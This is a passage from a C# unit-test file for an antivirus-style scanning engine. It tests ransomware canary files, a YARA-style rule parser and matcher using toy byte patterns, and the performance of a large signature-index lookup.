        Assert.False(RansomwareCanary.IsSelfWrite(Path.Combine(_dir, "report.docx"), DateTimeOffset.UtcNow));

        var threat = RansomwareCanary.ThreatFor(path!);
        Assert.Equal("Ransomware.CanaryTriggered", threat.ThreatName);
        Assert.Equal(ThreatSeverity.Critical, threat.Severity);
    }

    [Fact]
    public void Canary_FileName_IsDeterministic_AcrossRestarts()
    {
        Assert.Equal("!ManticoreCanary-1F85CB46.docx", RansomwareCanary.FileName("/tmp/manticore-canary-root/"));
    }

    [Fact]
    public void Canary_PreExistingFile_Deploy_DoesNotSuppressTamper()
    {
        Directory.CreateDirectory(_dir);
        var path = Path.Combine(_dir, RansomwareCanary.FileName(_dir));
        File.WriteAllText(path, "existing canary");
        var deployed = RansomwareCanary.Deploy(_dir);
        Assert.Equal(path, deployed);
        Assert.False(RansomwareCanary.IsSelfWrite(path, DateTimeOffset.UtcNow));
    }

    [Fact]
    public void Rule_MatchesPeModule_AndAtOffset_AndInRange()
    {
        var rule = YaraRule.Parse("""
            rule PeOffsetRange {
              meta:
                family = "Test"
              strings:
                $a = "MAGIC" ascii
                $b = "SECOND" ascii
              condition:
                pe.is_pe and pe.number_of_sections >= 2 and $a at 32 and $b in (32..96)
            }
            """);

        var pe = new byte[0x140];
        pe[0] = (byte)'M'; pe[1] = (byte)'Z';
        BitConverter.GetBytes(0x100).CopyTo(pe, 0x3C);
        pe[0x100] = (byte)'P'; pe[0x101] = (byte)'E';
        pe[0x106] = 3;
        "MAGIC"u8.CopyTo(pe.AsSpan(0x20));
        "SECOND"u8.CopyTo(pe.AsSpan(0x40));
        Assert.True(rule.Matches(pe, out _));

        var wrongSectionCount = (byte[])pe.Clone();
        wrongSectionCount[0x106] = 1;
        Assert.False(rule.Matches(wrongSectionCount, out _));

        var outOfRange = (byte[])pe.Clone();
        Array.Clear(outOfRange, 0x40, 6);
        "SECOND"u8.CopyTo(outOfRange.AsSpan(0x110));
        Assert.False(rule.Matches(outOfRange, out _));

        var notPe = (byte[])pe.Clone();
        notPe[0x100] = 0;
        Assert.False(rule.Matches(notPe, out _));
    }

    [Fact]
    public void Rule_MatchesRegex_WithFlags_AndFullWord()
    {
        var rule = YaraRule.Parse("""
            rule RegexRule {
              meta:
                family = "Test"
              strings:
                $a = /evil[0-9]{3}\.bin/i fullword
              condition:
                all of them
            }
            """);

        Assert.True(rule.Matches(Encoding.ASCII.GetBytes("drop EVIL123.bin now"), out _));
        Assert.False(rule.Matches(Encoding.ASCII.GetBytes("evil12.bin"), out _));
        Assert.False(rule.Matches(Encoding.ASCII.GetBytes("myevil123.bin"), out _));
    }

    private static SignatureDatabase RuleDb(params (string Name, string Rule)[] rules)
    {
        var db = new SignatureDatabase { Version = "test" };
        foreach (var (name, rule) in rules)
            db.Entries.Add(new SignatureEntry { Name = name, Rule = rule });
        db.RebuildIndex();
        return db;
    }

    private static byte[] UpperAsciiBytes(byte[] data)
    {
        var result = new byte[data.Length];
        for (var i = 0; i < data.Length; i++)
        {
            var b = data[i];
            result[i] = b is >= (byte)'a' and <= (byte)'z' ? (byte)(b - 32) : b;
        }
        return result;
    }

    private static string? MatchName(SignatureDatabase db, byte[] data) =>
        db.MatchRules(data, UpperAsciiBytes(data))?.Source.Name;

    [Fact]
    public void Rule_AnchorIndex_CoversConditionsAndAnchorsWithoutFalseMatches()
    {
        var db = RuleDb(
            ("MultiAll", """
                rule MultiAll {
                  meta:
                    family = "Test"
                  strings:
                    $a = "AAA1"
                    $b = "BBB2"
                  condition:
                    all of them
                }
                """),
            ("AnyTwo", """
                rule AnyTwo {
                  meta:
                    family = "Test"
                  strings:
                    $a = "CCC3"
                    $b = "DDD4"
                  condition:
                    any of them
                }
                """),
            ("RegexAlt", """
                rule RegexAlt {
                  meta:
                    family = "Test"
                  strings:
                    $a = /AB|CD/
                  condition:
                    all of them
                }
                """),
            ("RegexHex", """
                rule RegexHex {
                  meta:
                    family = "Test"
                  strings:
                    $a = /\x4D\x5A[\x90\xCC]\x00/
                  condition:
                    all of them
                }
                """),
            ("HexWild", """
                rule HexWild {
                  meta:
                    family = "Test"
                  strings:
                    $a = { ?? ?? 44 55 ?? 66 }
                  condition:
                    all of them
                }
                """),
            ("NoCase", """
                rule NoCase {
                  meta:
                    family = "Test"
                  strings:
                    $a = "HelloWide" nocase
                  condition:
                    all of them
                }
                """),
            ("FullWord", """
                rule FullWord {
                  meta:
                    family = "Test"
                  strings:
                    $a = "bad" fullword
                  condition:
                    all of them
                }
                """),
            ("AtOffset", """
                rule AtOffset {
                  meta:
                    family = "Test"
                  strings:
                    $a = "MAGIC"
                  condition:
                    $a at 2
                }
                """),
            ("RegexNoCase", """
                rule RegexNoCase {
                  meta:
                    family = "Test"
                  strings:
                    $a = /\x58\x59\x5A\x5A/i
                  condition:
                    all of them
                }
                """));
        Assert.Equal(7, db.IndexedRuleCount);
        Assert.Equal(2, db.FallbackRuleCount);
        var altRule = YaraRule.Parse("""
            rule Alt {
              meta:
                family = "Test"
              strings:
                $a = /AB|CD/
              condition:
                all of them
            }
            """);
        Assert.Null(altRule.Patterns[0].Anchor);

        Assert.Null(MatchName(db, Encoding.ASCII.GetBytes("AAA1")));
        Assert.Equal("MultiAll", MatchName(db, Encoding.ASCII.GetBytes("AAA1 BBB2")));
        Assert.Equal("AnyTwo", MatchName(db, Encoding.ASCII.GetBytes("DDD4")));
        Assert.Equal("RegexAlt", MatchName(db, Encoding.ASCII.GetBytes("CD")));
        Assert.Equal("RegexAlt", MatchName(db, Encoding.ASCII.GetBytes("AB")));
        Assert.Equal("RegexHex", MatchName(db, new byte[] { 0x4D, 0x5A, 0x90, 0x00 }));
        Assert.Null(MatchName(db, new byte[] { 0x4D, 0x5A, 0x91, 0x00 }));
        Assert.Equal("HexWild", MatchName(db, new byte[] { 0x01, 0x02, 0x44, 0x55, 0x07, 0x66 }));
        Assert.Null(MatchName(db, new byte[] { 0x01, 0x02, 0x44, 0x55, 0x07, 0x67 }));
        Assert.Equal("NoCase", MatchName(db, Encoding.ASCII.GetBytes("hellowide")));
        Assert.Null(MatchName(db, Encoding.ASCII.GetBytes("notbad")));
        Assert.Equal("FullWord", MatchName(db, Encoding.ASCII.GetBytes("a bad day")));
        Assert.Equal("AtOffset", MatchName(db, new byte[] { 0, 0, (byte)'M', (byte)'A', (byte)'G', (byte)'I', (byte)'C' }));
        Assert.Null(MatchName(db, Encoding.ASCII.GetBytes("MAGIC")));
        Assert.Equal("RegexNoCase", MatchName(db, Encoding.ASCII.GetBytes("xyzz")));
    }

    [Fact]
    public void Rule_AnchorIndex_HandlesOverlapsNameFilterWideAndRegexQuantifiers()
    {
        var shared = YaraRule.Parse("""
            rule Shared {
              meta:
                family = "Test"
              strings:
                $a = "ABCD"
                $b = "BC"
              condition:
                all of them
            }
            """);
        var sharedDb = RuleDb(("Shared", """
            rule Shared {
              meta:
                family = "Test"
              strings:
                $a = "ABCD"
                $b = "BC"
              condition:
                all of them
            }
            """));
        Assert.True(shared.Matches(Encoding.ASCII.GetBytes("ABCD"), out _));
        Assert.Equal("Shared", MatchName(sharedDb, Encoding.ASCII.GetBytes("ZABCDZ")));
        Assert.Null(MatchName(sharedDb, Encoding.ASCII.GetBytes("ABD")));

        var filterDb = RuleDb(("Filter", """
            rule Filter {
              meta:
                family = "Test"
              strings:
                $a1 = "needle"
                $a2 = "unused"
                $b = "other"
              condition:
                any of ($a*)
            }
            """));
        Assert.Equal("Filter", MatchName(filterDb, Encoding.ASCII.GetBytes("needle")));
        Assert.Equal("Filter", MatchName(filterDb, Encoding.ASCII.GetBytes("unused")));
        Assert.Null(MatchName(filterDb, Encoding.ASCII.GetBytes("other")));

        var wideDb = RuleDb(("Wide", """
            rule Wide {
              meta:
                family = "Test"
              strings:
                $a = "wide" nocase wide
              condition:
                all of them
            }
            """));
        Assert.Equal("Wide", MatchName(wideDb, Encoding.Unicode.GetBytes("WIDE")));

        var regexDb = RuleDb(
            ("Quantifier", """
                rule Quantifier {
                  meta:
                    family = "Test"
                  strings:
                    $a = /AB{2}C/
                  condition:
                    all of them
                }
                """),
            ("Optional", """
                rule Optional {
                  meta:
                    family = "Test"
                  strings:
                    $a = /A?BC/
                  condition:
                    all of them
                }
                """));
        Assert.Equal("Quantifier", MatchName(regexDb, Encoding.ASCII.GetBytes("ABBC")));
        Assert.Equal("Optional", MatchName(regexDb, Encoding.ASCII.GetBytes("ABC")));
        Assert.Equal("Optional", MatchName(regexDb, Encoding.ASCII.GetBytes("BC")));
        Assert.Null(MatchName(regexDb, Encoding.ASCII.GetBytes("AC")));
    }

    [Fact]
    public void Engine_RuleAndPatternIndexes_DetectLastEntryAtClamAvScale_WithoutTruncation()
    {
        var rules = new List<SignatureEntry>(80_001);
        for (var i = 0; i < 80_000; i++)
            rules.Add(new SignatureEntry
            {
                Name = $"R{i}",
                Rule = $"rule R{i} {{ meta: family = \"Test\" strings: $a = \"token_{i:D6}_xyz\" condition: all of them }}"
            });
        rules.Add(new SignatureEntry
        {
            Name = "TARGET_LAST",
            Rule = "rule TARGET_LAST { meta: family = \"Test\" strings: $a = \"NEEDLE_AT_END_98765\" condition: all of them }"
        });
        var db = new SignatureDatabase { Version = "test" };
        db.Entries.AddRange(rules);
        var build = System.Diagnostics.Stopwatch.StartNew();
        db.RebuildIndex();
        build.Stop();
        Assert.Equal(80_001, db.IndexedRuleCount);
        Assert.Equal(0, db.FallbackRuleCount);

        var data = new byte[5 * 1024 * 1024];
        new Random(42).NextBytes(data);
        "NEEDLE_AT_END_98765"u8.CopyTo(data.AsSpan(data.Length - 4096));
        var scan = System.Diagnostics.Stopwatch.StartNew();
        var match = db.MatchRules(data, Array.Empty<byte>());
        scan.Stop();
        Assert.NotNull(match);
        Assert.Equal("TARGET_LAST", match.Value.Source.Name);
        Assert.True(scan.ElapsedMilliseconds < 5000, $"rule scan took {scan.ElapsedMilliseconds} ms");
        Assert.True(build.ElapsedMilliseconds < 30_000, $"index build took {build.ElapsedMilliseconds} ms");

        var patterns = new List<SignatureEntry>(120_001);
        for (var i = 0; i < 120_000; i++)
            patterns.Add(new SignatureEntry { Name = $"P{i}", Pattern = $"PAT_{i:D6}_QQ" });
        patterns.Add(new SignatureEntry { Name = "PATTERN_TARGET_LAST", Pattern = "PATTERN_NEEDLE_LAST" });
        var pdb = new SignatureDatabase { Version = "test" };
        pdb.Entries.AddRange(patterns);
        pdb.RebuildIndex();
        Assert.Equal(120_001, pdb.IndexedPatternCount);
        var pdata = new byte[1024 * 1024];
        new Random(43).NextBytes(pdata);
        "PATTERN_NEEDLE_LAST"u8.CopyTo(pdata.AsSpan(pdata.Length - 2048));
        var pscan = System.Diagnostics.Stopwatch.StartNew();
        var pMatch = pdb.MatchPlainPatterns(pdata);
        pscan.Stop();
        Assert.NotNull(pMatch);
        Assert.Equal("PATTERN_TARGET_LAST", pMatch!.Name);
        Assert.True(pscan.ElapsedMilliseconds < 5000, $"pattern scan took {pscan.ElapsedMilliseconds} ms");
    }

    [Fact]
    public void RuleAndPatternIndex_RegexFullWordLineStartAndOverlapPriority()
    {
        var fullWordDb = RuleDb(("RegFull", """
            rule RegFull {
              meta:
                family = "Test"
              strings:
                $a = /bad/ fullword
              condition:
                all of them
            }
            """));
        Assert.Null(MatchName(fullWordDb, Encoding.ASCII.GetBytes("notbad")));
        Assert.Equal("RegFull", MatchName(fullWordDb, Encoding.ASCII.GetBytes("a bad day")));

        var lineDb = RuleDb(("LineStart", """
            rule LineStart {
              meta:
                family = "Test"
              strings:
                $a = /^ABC/
              condition:
                all of them
            }
            """));
        Assert.Equal("LineStart", MatchName(lineDb, Encoding.ASCII.GetBytes("ABC")));
        Assert.Null(MatchName(lineDb, Encoding.ASCII.GetBytes("XABC")));

        var pdb = new SignatureDatabase { Version = "test" };
        pdb.Entries.Add(new SignatureEntry { Name = "P_SHORT", Pattern = "BCD" });
        pdb.Entries.Add(new SignatureEntry { Name = "P_LONG", Pattern = "XYZW" });
        pdb.RebuildIndex();
        Assert.Equal("P_SHORT", pdb.MatchPlainPatterns(Encoding.ASCII.GetBytes("ZBCDEZ"))!.Name);
        Assert.Equal("P_LONG", pdb.MatchPlainPatterns(Encoding.ASCII.GetBytes("XYZW"))!.Name);
        Assert.Null(pdb.MatchPlainPatterns(Encoding.ASCII.GetBytes("XYZ")));
    }

    [Fact]
    public void Rule_MatchesXorEncodedStrings()
    {
        var single = YaraRule.Parse("""
            rule XorSingle {
              strings:
                $a = "HelloWorld" xor(0x05)
              condition:
                all of them
            }
            """);
        var plain = Encoding.ASCII.GetBytes("HelloWorld");
        var encoded = plain.Select(b => (byte)(b ^ 0x05)).ToArray();
        Assert.True(single.Matches(encoded, out _));
        Assert.False(single.Matches(plain, out _));

        var ranged = YaraRule.Parse("""
            rule XorRange {
              strings:
                $a = "HelloWorld" xor(1-10)
              condition:
                all of them
            }
            """);
        Assert.True(ranged.Matches(encoded, out _));
        Assert.Throws<FormatException>(() => YaraRule.Parse("""
            rule BadXor {
              strings:
                $a = "abc" xor(20-10)
              condition:
                all of them
            }
            """));
    }

    [Fact]
    public void Rule_NamedCountOfFilterRequiresRequestedMatches()
    {
        var rule = YaraRule.Parse("""
            rule NamedCount {
              strings:
                $a1 = "ALPHA"
                $a2 = "BRAVO"
                $b = "CHARLIE"
              condition:
                2 of ($a*)
            }
            """);
        Assert.False(rule.Matches(Encoding.ASCII.GetBytes("ALPHA CHARLIE"), out _));
        Assert.True(rule.Matches(Encoding.ASCII.GetBytes("ALPHA BRAVO CHARLIE"), out _));
    }

    private static PeAnalysis MakePe(double maxEntropy, bool wx, bool epOutside,
        string? imphash, int suspicious, bool signed) => new(
        IsPe: true, Imphash: imphash, HasAuthenticode: signed, MaxSectionEntropy: maxEntropy,
        EntryPointOutsideSections: epOutside, HasWritableExecutableSection: wx,
        SuspiciousImports: Enumerable.Range(0, suspicious).Select(i => $"set{i}: a, b, c").ToList(),
        SectionCount: 3);
}
